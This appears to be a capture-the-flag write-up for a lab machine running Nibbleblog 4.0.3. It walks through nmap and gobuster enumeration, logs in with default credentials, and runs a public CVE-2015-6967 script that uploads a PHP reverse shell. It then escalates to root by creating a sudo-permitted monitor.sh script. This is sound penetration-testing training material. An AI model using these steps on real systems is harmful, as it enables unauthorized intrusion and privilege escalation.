**NMAP Scan**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-25 16:30 -0700
Nmap scan report for 10.129.21.107
Host is up (0.086s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.49 seconds
```
- This only shows a basic html page shown below. 

![[Pasted image 20260625163930.png]]

**Webpage Enumeration**
- Viewing the main page's source code, we can see that there was a comment that was left behind stating a potential webpage directory that we can navigate to. 

![[Pasted image 20260625165255.png]]
- We are able to navigate to that page located at `http://<ip>/nibbleblog`. 

![[Pasted image 20260625165354.png]]
- Using `gobuster`, it shows that there are certain directories and files that we get hits on. 

```
┌──(kali)─(kali㉿kali)-[~]                                                        
└─$ gobuster dir -u http://10.129.21.107/nibbleblog -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
===============================================================
Gobuster v3.8.2                                                                                          
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.21.107/nibbleblog 
[+] Method:                  GET                 
[+] Threads:                 10                                                                          
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
[+] Negative Status codes:   404                                                                         
[+] User Agent:              gobuster/3.8.2                                                              
[+] Timeout:                 10s                                                                         
===============================================================                      
Starting gobuster in directory enumeration mode                                                          
===============================================================
admin                (Status: 301) [Size: 325] [--> http://10.129.21.107/nibbleblog/admin/]
plugins              (Status: 301) [Size: 327] [--> http://10.129.21.107/nibbleblog/plugins/]
themes               (Status: 301) [Size: 326] [--> http://10.129.21.107/nibbleblog/themes/]
content              (Status: 301) [Size: 327] [--> http://10.129.21.107/nibbleblog/content/]
languages            (Status: 301) [Size: 329] [--> http://10.129.21.107/nibbleblog/languages/]
README               (Status: 200) [Size: 4628]
Progress: 29200 / 29999 (97.34%)
```
- We see that we have the following directories that we can take a look at: 
	- admin
	- plugins
	- themes
	- content
	- languages
	- and a README File

**Investigating the README file**
```
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01

Site: http://www.nibbleblog.com
Blog: http://blog.nibbleblog.com
Help & Support: http://forum.nibbleblog.com
Documentation: http://docs.nibbleblog.com
```
- We now have identified the version number of nibbleblog being `v4.0.3`. Doing quick google search on the web, we see that there is an arbitrary file upload from and authenticated user. 
- Looking up the default creds for nibbleblog, the username is `admin` and password is `nibbles`.  

**Using CVE-2015-6967**
- https://github.com/dix0nym/CVE-2015-6967/tree/main
- Using the github repo above, there is a python script that automates this exploit for us. 
- Set up a netcat listener, and then we can run the python script to exploit the target. 
```
python3 exploit.py --url http://10.129.21.107/nibbleblog/ --username admin --password nibbles --payload ../../revshell.php 
[+] Login Successful.
[+] Upload likely successfull.
```

**User Enumeration**
- After successful log in as the user `nibbles`, running a `sudo -l` shows that there is a shell script that the user `nibbles` can run as root. 

```
nibbler@Nibbles:/home/nibbler$ sudo -l                                                                   
Matching Defaults entries for nibbler on Nibbles:   
    env_reset, mail_badpass,                                                                             
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin             
                                                                                                         
User nibbler may run the following commands on Nibbles:                                                  
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```

**Creating the Directories and File**
- `/home/nibbler/personal/stuff/monitor.sh` does not exist, however we can just simply create it and drop our payload into that shell script and execute it. 

```
nibbler@Nibbles:/home/nibbler/personal/stuff$ cat monitor.sh 
#!/bin/bash
cat /root/root.txt
```
